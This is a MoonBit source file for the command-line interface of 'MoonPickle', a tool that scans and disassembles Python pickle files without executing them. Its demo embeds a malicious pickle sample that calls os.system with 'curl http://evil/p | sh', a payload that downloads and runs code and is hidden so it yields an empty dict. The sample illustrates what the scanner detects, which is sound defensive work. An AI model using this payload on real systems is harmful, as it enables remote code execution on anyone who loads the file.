///|
fn parse_policy(name : String) -> @mp.Policy {
  match name {
    "strict" => @mp.Policy::StrictData
    "numpy" => @mp.Policy::NumPySafe
    _ => @mp.Policy::PyTorchSafe
  }
}

///|
fn hex_nibble(c : UInt16) -> Int32? {
  if c >= '0' && c <= '9' {
    Some(c.to_int() - 48)
  } else if c >= 'a' && c <= 'f' {
    Some(c.to_int() - 97 + 10)
  } else if c >= 'A' && c <= 'F' {
    Some(c.to_int() - 65 + 10)
  } else {
    None
  }
}

///|
fn decode_hex(hex : String) -> Bytes raise {
  let clean : Array[UInt16] = []
  for i in 0..<hex.length() {
    let ch = hex[i]
    if ch != ' ' && ch != '\n' && ch != '\r' && ch != '\t' {
      clean.push(ch)
    }
  }
  if clean.length() % 2 != 0 {
    fail("odd number of hex characters")
  }
  let out : Array[Byte] = []
  let mut i = 0
  while i < clean.length() {
    match (hex_nibble(clean[i]), hex_nibble(clean[i + 1])) {
      (Some(hi), Some(lo)) => out.push(((hi << 4) | lo).to_byte())
      _ => fail("invalid hex character")
    }
    i += 2
  }
  Bytes::from_array(out)
}

///|
fn encode_hex(bs : Bytes) -> String {
  let hex = "0123456789abcdef"
  let sb = StringBuilder()
  for i in 0..<bs.length() {
    let b = bs[i].to_int()
    sb.write_char(hex.get_char((b >> 4) & 0xf).unwrap_or('0'))
    sb.write_char(hex.get_char(b & 0xf).unwrap_or('0'))
  }
  sb.to_string()
}

///|
fn oparg_to_json(arg : @mp.OpArg) -> Json {
  match arg {
    @mp.OpArg::NoArg => Json::null()
    @mp.OpArg::IntArg(n) => Json::number(n.to_double())
    @mp.OpArg::UInt64Arg(n) => Json::string(n.to_string())
    @mp.OpArg::BigIntArg(n) => Json::string(n.to_string())
    @mp.OpArg::FloatArg(f) =>
      if f.is_nan() {
        Json::string("NaN")
      } else if f.is_pos_inf() {
        Json::string("Infinity")
      } else if f.is_neg_inf() {
        Json::string("-Infinity")
      } else {
        Json::number(f)
      }
    @mp.OpArg::BoolArg(b) => Json::boolean(b)
    @mp.OpArg::StrArg(s) => Json::string(s)
    @mp.OpArg::BytesArg(bs) => Json::string("hex:" + encode_hex(bs))
    @mp.OpArg::PairArg(m, n) => Json::array([Json::string(m), Json::string(n)])
  }
}

///|
fn run_demo() -> Unit raise {
  println("MoonPickle v0.1.0 — Built-in Self-Contained Demonstration\n")

  // 1. Safe Protocol 4 data
  let safe_val = @mp.Value::PDict([
    (@mp.Value::PStr("project"), @mp.Value::PStr("MoonPickle")),
    (@mp.Value::PStr("protocol"), @mp.Value::int(4)),
    (
      @mp.Value::PStr("scores"),
      @mp.Value::PList([@mp.Value::PFloat(0.98), @mp.Value::PFloat(0.99)]),
    ),
  ])
  let safe_bytes = @mp.encode(safe_val)
  let safe_rep = @mp.scan(safe_bytes[:], policy=@mp.Policy::StrictData)
  println("[1] Safe Protocol 4 Payload:")
  println("    Encoded bytes : \{safe_bytes.length()} B")
  println(
    "    Decoded repr  : \{@mp.execute(safe_bytes[:]).value.to_python_repr()}",
  )
  println(
    "    Verdict       : \{safe_rep.verdict} (risk \{safe_rep.risk_score}/100)\n",
  )

  // 2. Stealth POPped RCE
  let stealth : Bytes = b"cos\nsystem\n\x8c\x17curl http://evil/p | sh\x85R0}."
  let stealth_rep = @mp.scan(stealth[:], policy=@mp.Policy::PyTorchSafe)
  println("[2] Stealth POPped RCE (final value looks like empty dict {}):")
  println(
    "    Final value   : \{@mp.execute(stealth[:]).value.to_python_repr()}",
  )
  println(
    "    Verdict       : \{stealth_rep.verdict} (risk \{stealth_rep.risk_score}/100)",
  )
  for f in stealth_rep.findings {
    println(
      "    Finding       : [\{f.severity}] \{f.rule_id} @\{f.offset} — \{f.title}",
    )
  }
  println("")

  // 3. Disassembly preview
  println("[3] Bytecode Disassembly of Stealth Payload:")
  println(@mp.disassemble(stealth[:]))
}

///|
fn print_usage() -> Unit {
  let usage =
    #|MoonPickle — Zero-Execution Python Pickle (Protocol 0-5) Disassembler, Symbolic VM & ML Security Scanner
    #|
    #|Usage:
    #|  moonpickle demo
    #|  moonpickle scan [--policy strict|pytorch|numpy] [--format text|json|sarif] <file>
    #|  moonpickle dis <file>
    #|  moonpickle inspect [--format repr|json] <file>
    #|  moonpickle genops <file>
    #|  moonpickle roundtrip <file>
    #|  moonpickle scan-hex [--policy strict|pytorch|numpy] [--format text|json|sarif] <hex>
    #|
  println(usage)
}

///|
async fn main {
  let args = @env.args()
  if args.length() < 2 {
    print_usage()
    return
  }
  let cmd = args[1]
  match cmd {
    "demo" => run_demo()
    "help" | "--help" | "-h" => print_usage()
    "scan" => {
      let mut policy_name = "pytorch"
      let mut format = "text"
      let mut path = ""
      let mut i = 2
      while i < args.length() {
        let a = args[i]
        if a == "--policy" && i + 1 < args.length() {
          policy_name = args[i + 1]
          i += 2
        } else if a == "--format" && i + 1 < args.length() {
          format = args[i + 1]
          i += 2
        } else {
          path = a
          i += 1
        }
      }
      if path.is_empty() {
        fail("scan requires a file path")
      }
      let data = @fs.read_binary(path)
      let report = @mp.scan(data[:], policy=parse_policy(policy_name))
      match format {
        "json" => println(report.to_json_value().stringify(indent=2))
        "sarif" =>
          println(report.to_sarif_json(artifact_uri=path).stringify(indent=2))
        _ => println(report.to_text())
      }
    }
    "scan-hex" => {
      let mut policy_name = "pytorch"
      let mut format = "json"
      let mut hex_str = ""
      let mut i = 2
      while i < args.length() {
        let a = args[i]
        if a == "--policy" && i + 1 < args.length() {
          policy_name = args[i + 1]
          i += 2
        } else if a == "--format" && i + 1 < args.length() {
          format = args[i + 1]
          i += 2
        } else {
          hex_str = a
          i += 1
        }
      }
      let data = decode_hex(hex_str)
      let report = @mp.scan(data[:], policy=parse_policy(policy_name))
      match format {
        "sarif" => println(report.to_sarif_json().stringify())
        "text" => println(report.to_text())
        _ => println(report.to_json_value().stringify())
      }
    }
    "dis" => {
      if args.length() < 3 {
        fail("dis requires a file path")
      }
      let data = @fs.read_binary(args[2])
      println(@mp.disassemble(data[:]))
    }
    "inspect" => {
      let mut format = "json"
      let mut path = ""
      let mut i = 2
      while i < args.length() {
        if args[i] == "--format" && i + 1 < args.length() {
          format = args[i + 1]
          i += 2
        } else {
          path = args[i]
          i += 1
        }
      }
      if path.is_empty() {
        fail("inspect requires a file path")
      }
      let data = @fs.read_binary(path)
      let res = @mp.execute(data[:])
      if format == "repr" {
        println(res.value.to_python_repr())
      } else {
        let obj = Json::object({
          "protocol": Json::number(res.stream.effective_protocol().to_double()),
          "instructions": Json::number(
            res.stream.instructions.length().to_double(),
          ),
          "cycle_detected": Json::boolean(res.cycle_detected),
          "discarded_calls": Json::number(res.discarded_call_count.to_double()),
          "value": res.value.to_json_value(),
        })
        println(obj.stringify())
      }
    }
    "genops" => {
      if args.length() < 3 {
        fail("genops requires a file path")
      }
      let data = @fs.read_binary(args[2])
      let stream = @mp.decode(data[:])
      let ops : Array[Json] = []
      for inst in stream.instructions {
        ops.push(
          Json::object({
            "offset": Json::number(inst.offset.to_double()),
            "name": Json::string(inst.opcode.name()),
            "proto": Json::number(inst.proto.to_double()),
            "arg": oparg_to_json(inst.arg),
          }),
        )
      }
      println(Json::array(ops).stringify())
    }
    "roundtrip" => {
      if args.length() < 3 {
        fail("roundtrip requires a file path")
      }
      let data = @fs.read_binary(args[2])
      let exec = @mp.execute(data[:])
      let reencoded = @mp.encode(exec.value, protocol=4)
      println(encode_hex(reencoded))
    }
    _ => {
      print_usage()
      fail("unknown subcommand: \{cmd}")
    }
  }
}
